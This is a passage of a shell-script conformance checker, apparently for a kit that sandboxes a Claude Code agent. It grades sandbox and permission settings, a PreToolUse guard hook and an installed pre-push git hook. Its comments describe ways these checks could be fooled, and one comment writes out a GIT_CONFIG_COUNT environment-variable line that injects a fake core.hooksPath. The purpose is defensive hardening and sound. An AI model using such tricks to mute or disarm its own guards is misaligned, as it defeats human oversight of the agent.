  _bg_msgs=$(jq -r --argjson t "$GW_BD_TABLES" --arg home "${HOME:-}" "$GW_BD_JQ" "$_bg_f" 2>/dev/null) || { printf '%s\n' "FAIL: boundary: the grader could not read $_bg_l [in $_bg_l]"; return 1; }
  if [ -n "$_bg_lb" ] && jq -e '.sandbox.network.allowLocalBinding == true' "$_bg_f" >/dev/null 2>&1; then
    # The date passed the grammar in _gw_lb_since (digits and dashes), so it is safe in the sed text.
    _bg_msgs=$(printf '%s\n' "$_bg_msgs" | sed "s/^sandbox\.network\.allowLocalBinding is not false.*/~WARN sandbox.network.allowLocalBinding is true (declared local-bind, $_bg_lb; read from origin's default branch): the agent's processes can bind on 0.0.0.0 and reach every local listener (docs\/operations\/runtime-guards.md, What the sandbox profile allows, and why)/")
    _bg_lbt="the loopback bind is a declared grant"
  fi
  if [ -n "$_bg_msgs" ]; then
    # A line starting ~WARN or ~INFO is advice, not a gap: WARN for a setting that does nothing where it is, INFO for a stricter-than-default one.
    # Every FAIL, WARN and INFO line ends with the file or scope it graded (the PASS line opens with it): the committed file can pass while the merged settings fail, and an unlabelled FAIL read as a contradiction (SWAS-945, LB-D2).
    printf '%s\n' "$_bg_msgs" | while IFS= read -r _bg_m; do
      case "$_bg_m" in
        "~WARN "*) printf '%s\n' "WARN: boundary: ${_bg_m#"~WARN "} [in $_bg_l]" ;;
        "~INFO "*) printf '%s\n' "INFO: boundary: ${_bg_m#"~INFO "} [in $_bg_l]" ;;
        *) printf '%s\n' "FAIL: boundary: $_bg_m [in $_bg_l]" ;;
      esac
    done
    _bg_gaps=$(printf '%s\n' "$_bg_msgs" | grep -v -e '^~WARN ' -e '^~INFO ' || true)
    [ -z "$_bg_gaps" ] || _bg_rc=1
  fi
  _gw_sandbox_keys "$(jq -c . "$_bg_f")" "$_bg_l" || _bg_rc=1
  [ "$_bg_rc" -ne 0 ] || echo "PASS: boundary: $_bg_l carries the full agent-boundary default (sandbox on; read-deny paired with Read rules; the template carve-out only; WebFetch denied; no sockets; $_bg_lbt; the write belt paired with Edit rules)"
  return "$_bg_rc"
}

# _gw_boundary_leg <project-dir> -> grades the committed .claude/settings.json once it makes any boundary claim; N/A before (the default
# arrives as docs/patches/*.settings.patch, which the patch leg grades). An adopter tree is graded whenever it carries the claim.
_gw_boundary_leg() {
  _bl_f="$1/.claude/settings.json"
  [ -f "$_bl_f" ] || return 0
  if ! _gw_bd_claims "$_bl_f"; then
    echo "N/A: boundary default - .claude/settings.json makes no read-deny, template or WebFetch claim yet (the boundary default is not in this settings file; on a kit tree the patch leg grades the patch that carries it)"
    return 0
  fi
  _bl_rc=0
  _gw_boundary_grade "$_bl_f" "the committed .claude/settings.json" || _bl_rc=1   # MUT-LBCOMMITTED: no declaration is ever read for the committed file (G20 stands)
  # The EFFECTIVE document: Claude Code merges settings.local.json over the project file (scalars local over project, the sandbox lists
  # concatenate; _gw_merge_json mirrors that for the sandbox block). A local file that shadows the read-deny, allows unsandboxed commands or
  # adds an excluded command FAILS here. A local `enabled: false` is a human opt-out: WARN (preflight says boundary: OFF), not a failure,
  # so the kit's own maintainers' declared opt-out does not red the check in their main checkout.
  _bl_loc="$1/.claude/settings.local.json"
  if [ -f "$_bl_loc" ] && jq -e . "$_bl_loc" >/dev/null 2>&1; then
    # The local file passes the SAME strict gate as the project file (the merge below is jq's output and would hide a NUL, a repeated key or a NaN).
    if ! _gw_bd_gate "$_bl_loc" ".claude/settings.local.json"; then
      _bl_rc=1
    else
      _bl_m=$(mktemp 2>/dev/null) || _bl_m=""
      if [ -z "$_bl_m" ]; then
        printf '%s\n' "FAIL: boundary: could not merge settings.json with settings.local.json (no scratch file could be created), so the effective settings were NOT graded [in the effective settings (settings.json merged with settings.local.json)]"; _bl_rc=1
      elif ! _gw_merge_clash "$_bl_f" "$_bl_loc"; then
        printf '%s\n' "FAIL: boundary: settings.local.json replaces a list or object of settings.json with a different type (a scalar, null or another shape): the merge cannot be mirrored, and a replaced list is a dropped deny [in the effective settings (settings.json merged with settings.local.json)]"; _bl_rc=1
      elif ! _gw_merge_json "$_bl_f" "$_bl_loc" > "$_bl_m" 2>/dev/null; then
        printf '%s\n' "FAIL: boundary: could not merge settings.json with settings.local.json, so the effective settings were NOT graded [in the effective settings (settings.json merged with settings.local.json)]"; _bl_rc=1
      elif jq -e '.sandbox.enabled == false' "$_bl_m" >/dev/null 2>&1; then
        # L1: a local opt-out that is TRACKED by git reaches every clone, which is no longer a human's own choice on one machine.
        if _gw_git -C "$1" ls-files --error-unmatch .claude/settings.local.json >/dev/null 2>&1; then
          printf '%s\n' "FAIL: boundary: .claude/settings.local.json is tracked by git and turns the sandbox OFF: a committed opt-out reaches every clone (a local opt-out is untracked) [in .claude/settings.local.json]"; _bl_rc=1
        else
          echo "WARN: boundary: the effective settings (settings.json merged with settings.local.json) turn the sandbox OFF: a local opt-out. The boundary is not on in this checkout; preflight says boundary: OFF [in the effective settings (settings.json merged with settings.local.json)]"
        fi
      else
        # SWAS-945: a merged allowLocalBinding true is the declared WARN only when preflight's reader finds a local-bind declaration on origin's default branch; project and local scope only (user and managed are preflight's).
        _bl_lb=""
        if jq -e '.sandbox.network.allowLocalBinding == true' "$_bl_m" >/dev/null 2>&1; then _bl_lb=$(_gw_lb_since "$1") || _bl_lb=""; fi
        _gw_boundary_grade "$_bl_m" "the effective settings (settings.json merged with settings.local.json)" "$_bl_lb" || _bl_rc=1
      fi
      [ -z "$_bl_m" ] || rm -f "$_bl_m"
    fi
  fi
  return "$_bl_rc"
}

# _gw_boundary_only <project-dir> -> the boundary leg ALONE (`sparkwright doctor --boundary`): 0 = graded or N/A, 1 = FAIL, 2 = UNVERIFIED (jq absent, or jq
# cannot read a settings file). No new grading logic: the one grader above judges it.
_gw_boundary_only() {
  command -v jq >/dev/null 2>&1 || { echo "UNVERIFIED: jq absent"; return 2; }
  for _bo_f in "$1/.claude/settings.json" "$1/.claude/settings.local.json"; do
    [ -f "$_bo_f" ] || continue
    jq -e . "$_bo_f" >/dev/null 2>&1 || { echo "UNVERIFIED: jq could not read $_bo_f"; return 2; }
  done
  _gw_boundary_leg "$1"   # MUT-BOUNDARY-ONLY
}

# _gw_sha256 <file> -> the lowercase hex sha256 on stdout (empty when no tool is present).
_gw_sha256() {
  if command -v sha256sum >/dev/null 2>&1; then sha256sum "$1" 2>/dev/null | awk '{print $1}'
  elif command -v shasum >/dev/null 2>&1; then shasum -a 256 "$1" 2>/dev/null | awk '{print $1}'
  fi
}

# _gw_bp_one <project-dir> <patch> -> Q16's binds for one patch: it touches ONLY .claude/settings.json (no rename, create, delete or mode
# change), it applies to the committed file (forward = pending, reverse = already applied), its RESULT passes the grader, and its
# sha256 is recorded under docs/plans or docs/reviews, so the owner can check the file they apply against the file a reviewer read.
_gw_bp_one() {
  _bo_dir="$1"; _bo_n=${2##*/}; _bo_rc=0
  _bo_abs=$(CDPATH='' cd -- "$(dirname -- "$2")" 2>/dev/null && pwd -P) || { printf '%s\n' "FAIL: boundary patch: $_bo_n cannot be resolved"; return 1; }
  _bo_abs="$_bo_abs/$_bo_n"
  _bo_num=$(_gw_git apply --numstat "$_bo_abs" 2>/dev/null) || { printf '%s\n' "FAIL: boundary patch: $_bo_n is not a patch git can read"; return 1; }
  _bo_files=$(printf '%s\n' "$_bo_num" | awk -F'\t' '{print $3}')
  _bo_sum=$(_gw_git apply --summary "$_bo_abs" 2>/dev/null) || _bo_sum="unreadable"
  if [ "$_bo_files" = ".claude/settings.json" ] && [ -z "$_bo_sum" ]; then
    echo "PASS: boundary patch: $_bo_n touches only .claude/settings.json (no rename, create, delete or mode change)"
  else
    printf '%s\n' "FAIL: boundary patch: $_bo_n touches more than .claude/settings.json, or renames, creates, deletes or changes a mode (Q16: the patch is one file)"; _bo_rc=1
  fi
  _bo_t=$(mktemp -d 2>/dev/null) || { printf '%s\n' "FAIL: boundary patch: could not create a scratch directory for $_bo_n"; return 1; }
  mkdir -p "$_bo_t/.claude"
  if ! cp "$_bo_dir/.claude/settings.json" "$_bo_t/.claude/settings.json" 2>/dev/null; then
    printf '%s\n' "FAIL: boundary patch: there is no .claude/settings.json to apply $_bo_n to"; rm -rf "$_bo_t"; return 1
  fi
  if ( cd "$_bo_t" && _gw_git apply --check "$_bo_abs" ) >/dev/null 2>&1; then
    if ! ( cd "$_bo_t" && _gw_git apply "$_bo_abs" ) >/dev/null 2>&1; then
      printf '%s\n' "FAIL: boundary patch: $_bo_n passed --check but did not apply"; _bo_rc=1
    elif _gw_boundary_grade "$_bo_t/.claude/settings.json" "the patched .claude/settings.json ($_bo_n)"; then
      echo "PASS: boundary patch: $_bo_n applies cleanly and its result passes the boundary grader (pending: the owner applies it)"
    else
      printf '%s\n' "FAIL: boundary patch: $_bo_n applies, but its result fails the boundary grader"; _bo_rc=1
    fi
  elif ( cd "$_bo_t" && _gw_git apply --check --reverse "$_bo_abs" ) >/dev/null 2>&1; then
    echo "PASS: boundary patch: $_bo_n is already applied (the committed .claude/settings.json is graded as the shipped default)"
  elif _gw_bd_claims "$_bo_dir/.claude/settings.json" && _gw_boundary_grade "$_bo_dir/.claude/settings.json" "the committed .claude/settings.json" >/dev/null 2>&1; then
    # Retired: the owner's apply commit may `git rm` the patch, and a later edit to the file moves it past the patch. The committed file is
    # graded by the committed-default leg, so nothing is left unjudged; a patch that does not apply to a file that FAILS is still a FAIL.
    echo "N/A: boundary patch: $_bo_n applies in neither direction; patch retired (the committed .claude/settings.json is graded by the committed-default leg)"
    rm -rf "$_bo_t"
    return "$_bo_rc"
  else
    printf '%s\n' "FAIL: boundary patch: $_bo_n does not apply to .claude/settings.json, forward or reverse (the file moved since the patch was written)"; _bo_rc=1
  fi
  rm -rf "$_bo_t"
  _bo_sha=$(_gw_sha256 "$_bo_abs")
  if [ -z "$_bo_sha" ]; then
    printf '%s\n' "FAIL: boundary patch: no sha256 tool (sha256sum or shasum) to record $_bo_n with"; _bo_rc=1
  elif grep -rqF -- "$_bo_sha" "$_bo_dir/docs/plans" "$_bo_dir/docs/reviews" 2>/dev/null; then
    echo "PASS: boundary patch: the sha256 of $_bo_n is recorded under docs/plans or docs/reviews"
  else
    printf '%s\n' "FAIL: boundary patch: the sha256 is not recorded under docs/plans or docs/reviews for $_bo_n (record $_bo_sha in the plan and the review record, so the owner can check the file they apply)"; _bo_rc=1
  fi
  return "$_bo_rc"
}

# _gw_boundary_patch_leg <project-dir> -> runs _gw_bp_one on every docs/patches/*.settings.patch of a KIT-SOURCE tree. N/A elsewhere (an
# adopter's export-ignores docs/patches/) and when no patch is present.
_gw_boundary_patch_leg() {
  _gw_kitsource "$1" || { echo "N/A: boundary patch leg - not a kit-source tree"; return 0; }
  _bp_n=0; _bp_rc=0
  for _bp_f in "$1"/docs/patches/*.settings.patch; do
    [ -f "$_bp_f" ] || continue
    _bp_n=$((_bp_n + 1))
    _gw_bp_one "$1" "$_bp_f" || _bp_rc=1
  done
  [ "$_bp_n" -gt 0 ] || { echo "N/A: boundary patch leg - no docs/patches/*.settings.patch in this tree"; return 0; }
  return "$_bp_rc"
}

# ── B3 rung-leg helpers (production code — pre-marker, swept by non-vacuity.sh) ────────────────────

# _gw_qualifies <dir> -> 0 iff <dir> carries an adopter marker (ENGINEERING-PRINCIPLES.md) OR a
# kit-source marker (docs/ROADMAP-KIT.md / .github/workflows/golden-path.yml). Reused VERBATIM in
# shape from conformance/verify-enforced-wired.sh's _must_have_workflow (:265-285) — the same
# first-run-green resolution: neither ⇒ an unincepted/raw-export tree, where an unconditional rung
# assert would red the kit's own CI permanently. Polarity note (design Δ2): this is NOT --kitself —
# that would N/A exactly the adopter trees the rung exists to protect.
_gw_qualifies() {
  { [ -f "$1/ENGINEERING-PRINCIPLES.md" ] || [ -f "$1/docs/ROADMAP-KIT.md" ] || [ -f "$1/.github/workflows/golden-path.yml" ]; }
}

# _gw_hostile <string> -> 0 iff it carries a control character (Rule 2, scripts/preflight.sh
# guard_path_hostile). RED verdicts below name the resolved hook path; a path/config value carrying a
# real control character (e.g. a literal newline) can forge extra output lines into this check's
# verdict, so it is refused WITHOUT being printed rather than sanitized.
_gw_hostile() {
  case "$1" in *[[:cntrl:]]*) return 0 ;; *) return 1 ;; esac
}

# _gw_git <git-args...> -> runs git with the AMBIENT GIT_DIR/GIT_COMMON_DIR/GIT_WORK_TREE/
# GIT_INDEX_FILE/GIT_CONFIG_COUNT/GIT_CONFIG_GLOBAL/GIT_CONFIG_SYSTEM/GIT_CONFIG_NOSYSTEM/
# GIT_CONFIG/GIT_CONFIG_PARAMETERS stripped (review round 1, SEC HIGH-1; B3 r3 MED-A widens the
# set; B3 r4 closes it). Every git call the rung leg makes goes
# through this, never a bare `git`: the first four env vars override git's OWN `-C <dir>`
# resolution — measured: with GIT_DIR pointing at a FRESH fixture's .git, `git -C <a STALE dir>
# rev-parse --git-path ...` silently answers about the FRESH fixture instead of the dir actually
# named on the command line, manufacturing a green (FRESH rc 0) on a tree that is actually stale,
# or a Δ6 N/A on a tree that has no .git of its own at all. The GIT_CONFIG_* family is the SAME
# class of hole on the config-resolution side, not the repo-resolution side: `GIT_CONFIG_COUNT=1
# GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=<anywhere>` injects a fake `core.hooksPath`
# into every `git config --get` this leg runs (measured: it mutes a genuinely STALE tree into the
# disclosed "core.hooksPath redirects hooks to ..." N/A instead of the STALE verdict) — the header's
# "ambient env cannot reroute the check" claim did not yet cover it. Everything below runs inside a
# subshell and is LOCAL to it; it never touches the caller's environment, so the CI/GITHUB_ACTIONS
# N/A route above is unaffected.
# ⚠️ `env -u`, NOT `unset` (whole-branch review I-1 / security L1, 2026-09-18): in bash-as-/bin/sh,
# `unset` of a var that carried a TEMPORARY PREFIX assignment over an ALREADY-EXPORTED one RESTORES
# the exported value instead of removing it — measured on the locator family too, where a forged
# `GIT_DIR=<donor>/.git GIT_WORK_TREE=<tree>` survived and the donor's config was read. `env -u`
# removes the name from the CHILD environment whatever the shell's unset semantics are. It is not in
# POSIX, but it is in GNU coreutils, the BSDs (macOS included) and BusyBox — the same portability
# floor the kit already assumes. COUNT=0/PARAMETERS='' stay ASSIGNMENTS on purpose: git needs them
# INERT, not absent, and a repo-local key must still be readable.
_gw_git() {
  ( GIT_CONFIG_COUNT=0; GIT_CONFIG_PARAMETERS=''
    export GIT_CONFIG_COUNT GIT_CONFIG_PARAMETERS
    env -u GIT_DIR -u GIT_COMMON_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE -u GIT_CONFIG_GLOBAL \
        -u GIT_CONFIG_SYSTEM -u GIT_CONFIG_NOSYSTEM -u GIT_CONFIG -u GIT_CEILING_DIRECTORIES -u GIT_OBJECT_DIRECTORY -u GIT_ALTERNATE_OBJECT_DIRECTORIES -u GIT_NAMESPACE git "$@" )
}

# _gw_resolve <path> -> its physical form, resolving the PARENT only; rc 1 when unresolvable. Ported
# from scripts/preflight.sh guard_resolve (Rule 3): existence-independent for the LAST path component
# only, which is exactly right here — the last component (the hooks-dir leaf) may legitimately not
# exist yet, and treating that as "unresolvable, stay quiet" would be a fail-open.
_gw_resolve() {
  _gwr_d=$(dirname -- "$1") || return 1
  _gwr_b=$(basename -- "$1") || return 1
  _gwr_p=$( CDPATH='' cd -- "$_gwr_d" 2>/dev/null && pwd -P ) || return 1
  [ -n "$_gwr_p" ] || return 1
  case "$_gwr_b" in
    .|/) printf '%s\n' "$_gwr_p" ;;
    ..)  ( CDPATH='' cd -- "$_gwr_p/.." 2>/dev/null && pwd -P ) || return 1 ;;
    *)   printf '%s\n' "${_gwr_p%/}/$_gwr_b" ;;
  esac
}

# _gw_is_linked <dir> -> 0 iff <dir> is a LINKED (non-primary) worktree. Compares git's OWN
# resolution of <dir>'s git-dir (which dereferences a `.git` POINTER FILE exactly the way git itself
# does, whether that pointer names a linked-worktree admin dir or a `--separate-git-dir`
# relocation) against its git-common-dir — both via `_gw_git` (SEC HIGH-1 immune). Review round 1,
# SEC M2: replaces the measured-wider `[ -d "$dir/.git" ]` test, which read EVERY relocated `.git` —
# including a `--separate-git-dir` MAIN worktree, whose git-dir EQUALS its git-common-dir and which
# must take the full ladder incl. freshness — as "linked". A genuinely linked (`git worktree add`)
# checkout's git-dir is its OWN `<main>/.git/worktrees/<name>` admin dir, which differs from the
# shared git-common-dir; that difference — not the mere presence of a `.git` FILE instead of a
# directory — is what "linked" means. Any resolution failure defaults to "not linked" (rc 1): by
# this point in the leg `is-inside-work-tree` has already succeeded, so both should always resolve.
_gw_is_linked() {
  _gwl_gd=$(_gw_git -C "$1" rev-parse --git-dir 2>/dev/null) || return 1
  _gwl_cd=$(_gw_git -C "$1" rev-parse --git-common-dir 2>/dev/null) || return 1
  [ -n "$_gwl_gd" ] && [ -n "$_gwl_cd" ] || return 1
  case "$_gwl_gd" in /*) : ;; *) _gwl_gd="$1/$_gwl_gd" ;; esac
  case "$_gwl_cd" in /*) : ;; *) _gwl_cd="$1/$_gwl_cd" ;; esac
  _gwl_gdr=$(_gw_resolve "$_gwl_gd") || return 1
  _gwl_cdr=$(_gw_resolve "$_gwl_cd") || return 1
  [ "$_gwl_gdr" != "$_gwl_cdr" ]
}

# _gw_hookspath_noop <core.hooksPath value> <dir> -> 0 iff it names <dir>'s own DEFAULT hooks dir.
# Condensed port of scripts/preflight.sh guard_hookspath_is_noop (design D2): a value that merely
# NAMES the repo's default hooks dir (some tooling writes exactly ".git/hooks") redirects NOTHING and
# must not be treated as foreign-managed; compared as PHYSICAL directories via _gw_resolve. Both git
# calls run through _gw_git (SEC HIGH-1). NOT ported: preflight's main-worktree retry for a relative
# value read from a LINKED WORKTREE.
#
# CORRECTION (review round 1, REV H1) — the claim that used to sit here ("Δ6 already routes every
# linked worktree to a disclosed freshness N/A regardless of this predicate's answer, so that
# refinement has no independent effect on this check's verdict") was measured FALSE: a linked
# worktree with a RELATIVE core.hooksPath that this predicate calls "not noop" used to take the
# disclosed redirect N/A even though the redirect resolves to nothing there and hooks are actually
# disabled — "hooks disabled, check says redirect N/A + OK". check_dir no longer takes that N/A for
# a linked+relative case; it falls through to the ladder instead (see check_dir), which reds the
# dangling target as absent and names the redirect as the cause. This predicate's residual,
# documented gap (the un-ported main-worktree retry) now only affects whether a genuinely-noop
# relative value in a LINKED worktree is correctly recognized as noop — narrower than before, and
# still no dedicated selftest fixture exercises that specific refinement.
_gw_hookspath_noop() {
  _hn_cd=$(_gw_git -C "$2" rev-parse --git-common-dir 2>/dev/null) || return 1
  [ -n "$_hn_cd" ] || return 1
  case "$_hn_cd" in /*) : ;; *) _hn_cd="$2/$_hn_cd" ;; esac
  _hn_def=$(_gw_resolve "$_hn_cd/hooks") || _hn_def=""
  case "$1" in
    /*) _hn_abs=$(_gw_resolve "$1") || _hn_abs="" ;;
    *)  _hn_top=$(_gw_git -C "$2" rev-parse --show-toplevel 2>/dev/null) || _hn_top=""
        _hn_abs=""
        [ -z "$_hn_top" ] || _hn_abs=$(_gw_resolve "$_hn_top/$1") || _hn_abs="" ;;
  esac
  [ -n "$_hn_abs" ] && [ -n "$_hn_def" ] && [ "$_hn_abs" = "$_hn_def" ]
}

# _gw_hookspath_tracked <core.hooksPath value> <dir> -> 0 iff it names <dir>'s OWN tracked hooks/
# directory — the checkout's <toplevel>/hooks, which is where the kit's `hooks/pre-push` lives.
# Δ1 (HOOK-INSTALL-RECURS-PER-SLICE): that value is NOT a foreign redirect and must never take the D2
# disclosed skip — it is the kit's TRACKED-HOOKS MODE, in which the tracked file IS the live hook and
# the re-copy treadmill ends. Sibling of _gw_hookspath_noop above (same _gw_resolve physical compare,
# same _gw_git containment); only the DIRECTORY it compares against differs: the noop predicate asks
# "is this the default .git/hooks?", this one asks "is this the tree's own tracked hooks/?".
# Resolution rule: git resolves a RELATIVE core.hooksPath against the TOP-LEVEL of the working tree
# (measured on git 2.48.1: from a subdirectory, `git rev-parse --git-path hooks/pre-push` answers
# `../hooks/pre-push`), so the relative arm below is toplevel-anchored, not cwd-anchored. In a LINKED
# worktree --show-toplevel is that checkout's own root, which is exactly right: a linked worktree has
# its own hooks/ and its own HEAD, so both sides of the freshness compare live in THAT checkout.
_gw_hookspath_tracked() {
  _ht_top=$(_gw_git -C "$2" rev-parse --show-toplevel 2>/dev/null) || return 1
  [ -n "$_ht_top" ] || return 1
  _ht_want=$(_gw_resolve "$_ht_top/hooks") || _ht_want=""
  case "$1" in
    /*) _ht_abs=$(_gw_resolve "$1") || _ht_abs="" ;;
    *)  _ht_abs=$(_gw_resolve "$_ht_top/$1") || _ht_abs="" ;;
  esac
  [ -n "$_ht_abs" ] && [ -n "$_ht_want" ] && [ "$_ht_abs" = "$_ht_want" ]
}

# _gw_kitsource <dir> -> 0 iff <dir> carries a KIT-SOURCE marker: _gw_qualifies's markers MINUS the
# adopter one (ENGINEERING-PRINCIPLES.md). Δ2 splits the foreign-redirect face by TREE KIND, and this
# is the split key. On the kit's own repo a hooksPath pointing at neither the default nor the tracked
# hooks/ dir means the rung was DISARMED — a FAIL. On an ADOPTER tree the same value is a husky /
# lefthook user legitimately owning their hooks dir, and D2's disclosed skip stands verbatim: never
# green, never red, not the kit's to judge. Both markers are `export-ignore`d (.gitattributes), so an
# adopter who copied the whole export tree does NOT accidentally read as kit-source.
_gw_kitsource() {
  { [ -f "$1/docs/ROADMAP-KIT.md" ] || [ -f "$1/.github/workflows/golden-path.yml" ]; }
}

# _gw_head_matches <dir> <file> -> 0 = <file> is byte-identical to HEAD:hooks/pre-push · 1 = it DIFFERS
# · 2 = the tracked blob could not be materialized (its own verdict at the call site — an unverifiable
# compare is NEVER reported as a match). Extracted from the ladder's inline compare so tracked-hooks
# mode can run it BEFORE the marker test (review round 1 BLOCKER) without duplicating the mktemp/show
# dance. Reads the TRACKED blob at HEAD, never the working-tree file, and goes through _gw_git so the
# env-reroute containment (SEC HIGH-1) covers it like every other git call in this leg.
_gw_head_matches() {
  _hm_t=$(mktemp 2>/dev/null) || return 2
  if ! _gw_git -C "$1" show "HEAD:hooks/pre-push" > "$_hm_t" 2>/dev/null; then rm -f "$_hm_t"; return 2; fi
  if cmp -s "$_hm_t" "$2" 2>/dev/null; then rm -f "$_hm_t"; return 0; fi
  rm -f "$_hm_t"; return 1
}

check_dir() {
  dir="$1"
  mode="${2:-full}"
  # B3 r3 LOW-A: refuse the WHOLE check on a control-char project-dir path BEFORE printing
  # anything — hoisted from the pre-push-rung-only guard below (SEC M1 + REV L1), which left the
  # rung-1 legs (settings.json / guard.sh) free to interpolate $dir-derived $S/$H into their own
  # FAIL lines first. Static refusal, no path printed, matching the rung-leg's own discipline.
  if _gw_hostile "$dir"; then
    echo "FAIL: refusing to evaluate: the project directory path contains a CONTROL CHARACTER"
    return 1
  fi
  S="$dir/.claude/settings.json"
  H="$dir/.claude/hooks/guard.sh"
  fail=0
  fail2=0
  unverified=0

  if [ ! -f "$S" ]; then
    printf '%s\n' "FAIL: $S missing — no .claude/ settings to register the guard"; fail=1
  elif ! grep -q 'PreToolUse' "$S" || ! grep -qE '"command".*guard\.sh' "$S"; then
    # require guard.sh inside a "command" value (an actually-invoked hook), not a stray
    # mention elsewhere in the JSON — closes a false-pass on a guard.sh reference in prose.
    printf '%s\n' "FAIL: $S does not register the guard (need a PreToolUse hook whose command runs guard.sh)"; fail=1
  else
    echo "PASS: guard registered as a PreToolUse hook in settings.json"
    # STRUCTURAL: the matcher of the guard.sh hook must admit the mutating tools. A green
    # "guard wired" must not be possible with a matcher (e.g. "Read") that never routes a
    # mutating call to the hook. Use the matcher as an ERE and require each tool to match it.
    if command -v jq >/dev/null 2>&1; then
      matcher=$(jq -r '.hooks.PreToolUse[]? | select(any(.hooks[]?; (.command // "") | test("guard\\.sh"))) | .matcher // empty' "$S" 2>/dev/null | head -n1)
      if [ -z "$matcher" ]; then
        echo "FAIL: could not resolve the matcher of the PreToolUse hook that runs guard.sh"; fail=1
      else
        missing=''; _gw_gerr=0
        # Anchored full-match (^(...)$) mirrors Claude's tool-name matching, so a degenerate
        # matcher like '.' can't false-pass and '.*' (admits all) correctly passes.
        for t in $MUTATING_TOOLS; do
          if _gw_ge=$(printf '%s\n' "$t" | grep -Eq "^($matcher)$" 2>&1); then   # GWM-GR
            :
          else
            _gw_gr=$?
            case $_gw_gr in
              1) missing="$missing $t" ;;
              *) echo "FAIL: guard-wired grader error — grep exited rc=$_gw_gr while matching tool '$t' against the matcher '$matcher' (stderr: ${_gw_ge:-none}); this is an error, not 'does not admit'"; fail=1; _gw_gerr=1 ;;   # GWM-GE
            esac
          fi
        done
        if [ -n "$missing" ]; then
          echo "FAIL: guard matcher '$matcher' does not admit mutating tool(s):$missing — the guard would be DARK for them"; fail=1
        elif [ "$_gw_gerr" = 0 ]; then
          echo "PASS: guard matcher '$matcher' admits the mutating tools (Bash/Write/Edit/NotebookEdit/mcp__*)"
        fi
      fi
      _gw_canon_leg "$dir" || fail=1
      # The OS layer below the text guard: the sandbox block's load-bearing keys. Not part of the
      # PreToolUse-only scope, so --rung1-only does not evaluate it.
      if [ "$mode" != "rung1only" ]; then
        _gw_brownfield_leg "$dir" || fail=1
        _gw_dayone_text_leg "$dir" || fail=1
        _gw_ec_bite_leg "$dir" || fail=1
        _gw_sandbox_leg "$dir" || fail=1
        _gw_boundary_leg "$dir" || fail=1
        _gw_boundary_patch_leg "$dir" || fail=1
        _gw_template_check "$dir" || fail=1
      fi
    else
      echo "UNVERIFIED: jq absent — cannot structurally confirm the matcher admits mutating tools; install jq"
      unverified=1
    fi
  fi

  if [ ! -f "$H" ]; then
    printf '%s\n' "FAIL: $H missing — the guard hook script is absent"; fail=1
  elif ! sh -n "$H" 2>/dev/null; then
    printf '%s\n' "FAIL: $H is not a valid sh script"; fail=1
  else
    echo "PASS: guard hook present and parses"
  fi

  # ── B3 — the SECOND rung: the installed .git/hooks/pre-push git hook (design D1: extends
  # check_dir, wired through its OWN `fail2` accumulator — kept separate from the PreToolUse legs'
  # `fail` above so the FAIL summary can name which rung actually failed (review round 1, REV M2) —
  # the failure sets the accumulator in PROSE below, never as a literal inside a comment, so the
  # phantom-accumulator trap cannot mistake a comment for a live leg). Runs ONLY on a qualifying tree
  # and outside CI (Δ2 — the load-bearing N/A ladder; an unconditional assert reds the kit's own
  # first-run-green CI proof on a fresh checkout with no hooks installed at all), and is skipped
  # entirely under --rung1-only (design item 10).
  if [ "$mode" != "rung1only" ]; then
    # SEC M1 + REV L1 (review round 1, item 4a): the hostile-$dir refusal now lives at the TOP of
    # check_dir (B3 r3 LOW-A) — hoisted above the rung-1 legs too, so this branch no longer needs
    # its own copy; a hostile $dir already returned 1 before reaching here.
    if ! _gw_qualifies "$dir"; then
      printf '%s\n' "N/A: pre-push rung — $dir carries neither an adopter marker (ENGINEERING-PRINCIPLES.md) nor a kit-source marker (docs/ROADMAP-KIT.md / .github/workflows/golden-path.yml); nothing to certify here"
    elif [ -n "${CI:-}${GITHUB_ACTIONS:-}" ]; then
      echo "N/A: pre-push rung — CI/GITHUB_ACTIONS is set; nobody pushes from a CI runner (disclosed hole: exporting CI=1 locally also mutes this leg)"
    elif ! _gw_git -C "$dir" rev-parse --is-inside-work-tree >/dev/null 2>&1; then
      printf '%s\n' "N/A: pre-push rung — $dir is not a git work tree"
    else
      _gw_hook=$(_gw_git -C "$dir" rev-parse --git-path hooks/pre-push 2>/dev/null) || _gw_hook=""
      # Absolutize (incept.sh :1087-1094 shape): --git-path answers relative to $dir, and a relative
      # path here would make every message below unreadable outside the dir the check happened to run in.
      case "$_gw_hook" in
        /*|"") : ;;
        *) _gw_hook="$dir/$_gw_hook" ;;
      esac
      _gw_hook_unresolvable=0
      _gw_hookdir=$(dirname -- "$_gw_hook" 2>/dev/null) || _gw_hookdir=""
      if [ -n "$_gw_hookdir" ] && [ -d "$_gw_hookdir" ]; then
        # SEC L3 (review round 1, item 9): guarded — an unsearchable hooks dir (perms/race) must
        # FAIL closed with a printed line, never silently kill the script mid-verdict under `set -e`.
        _gw_hookdir_r=$( CDPATH='' cd -- "$_gw_hookdir" 2>/dev/null && pwd -P ) || { printf '%s\n' "FAIL: pre-push rung — could not resolve $_gw_hookdir (unsearchable directory?) while locating the installed hook"; fail2=1; _gw_hook_unresolvable=1; }
        if [ "$_gw_hook_unresolvable" -eq 0 ]; then
          _gw_hook="$_gw_hookdir_r/$(basename -- "$_gw_hook")"
        fi
      fi
      if [ "$_gw_hook_unresolvable" -eq 1 ]; then
        : # already reported above
      elif [ -z "$_gw_hook" ]; then
        echo "N/A: pre-push rung — could not resolve the installed hook path via 'git rev-parse --git-path hooks/pre-push'"
      else
        _gw_hp=$(_gw_git -C "$dir" config --get core.hooksPath 2>/dev/null) || _gw_hp=""
        if _gw_is_linked "$dir"; then _gw_linked=1; else _gw_linked=0; fi
        _gw_redirect_done=0
        _gw_redirect_note=""
        # Δ1: which INSTALL MODE this tree runs. `installed` = the copy at the default hooks dir (the
        # original, unchanged ladder). `tracked` = core.hooksPath names the tree's own tracked hooks/,
        # so hooks/pre-push IS the live hook. The ladder below is SHARED — `git rev-parse --git-path
        # hooks/pre-push` already respects the setting (measured), so it walks the right file either
        # way and its byte compare against HEAD:hooks/pre-push is the freshness BOTH modes need. Only
        # the wording, the remedies and the two linked-worktree branches are mode-aware.
        _gw_mode=installed
        if [ -n "$_gw_hp" ] && ! _gw_hookspath_noop "$_gw_hp" "$dir"; then
          # core.hooksPath looks like a genuine redirect elsewhere — a husky/lefthook adopter may
          # own that dir; the kit neither installs into it nor passes judgment on what's there (D2).
          if _gw_hostile "$_gw_hp"; then
            # SEC M1 + REV L1 (item 4c): the hooksPath branch is checked BEFORE the resolved-hook
